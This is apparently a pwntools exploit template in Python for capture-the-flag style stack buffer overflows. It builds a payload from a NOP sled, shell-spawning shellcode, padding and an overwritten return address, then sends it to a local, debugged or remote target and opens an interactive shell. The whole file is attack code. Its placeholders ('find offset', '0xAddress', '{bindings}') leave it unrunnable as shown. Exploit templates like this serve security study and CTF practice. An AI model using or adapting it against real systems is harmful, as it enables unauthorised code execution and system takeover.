#!/usr/bin/env python3
from IPython import embed
from pwn import *


{bindings}
context.binary = elf

gdbscript = """
b *main
c
"""


def connect():
    if args.REMOTE:
        io = remote("addr", 1337)
    elif args.GDB:
        context.terminal = ["zellij", "run", "--"]
        io = gdb.debug(elf.path, gdbscript=gdbscript)
    else:
        io = process([elf.path])
    return io


def create_payload(
    padding: int, address: int, trap: bool = False, shellcode: bytes | None = None
) -> bytes:
    """
    stack buffer overflow
    padding: from pattern search
    address: RIP where to jump (buffer address / start of shellcode)
    shellcode: shellcode to inject. (default is shellcraft amd64.linux.sh)
    trap: prepend shellcode with breakpoint instruction (\xcc on i386/x86_64)
       this is useful for debugging.
    """

    if shellcode is None:
        shellcode = asm(shellcraft.amd64.linux.sh())

    nop = b"\x90"
    sled = 30
    sig_breakpoint = b"\xcc"  # this is to check if i control the $rip. da mein shellcode anfälliger für probleme ist.
    # When putting this before my shellcode i aim to get:  -5 (SIGTRAP)
    if trap:
        shellcode = sig_breakpoint + shellcode

    # create payload: nopsled +(trap)+ shellcode + padding + Address; total len==136+8
    payload = b""
    payload += nop * sled + shellcode
    payload += b"A" * (padding - len(payload)) + address
    return payload


def main():
    io = connect()

    # adapt payload as needed :)
    padding = int("find offset")
    address = "0xAddress"

    payload = create_payload(padding, address, trap=args.TRAP)
    io.sendline(payload)

    if args.GDB:
        embed()  # interactive debug
    else:
        io.interactive()


if __name__ == "__main__":
    main()
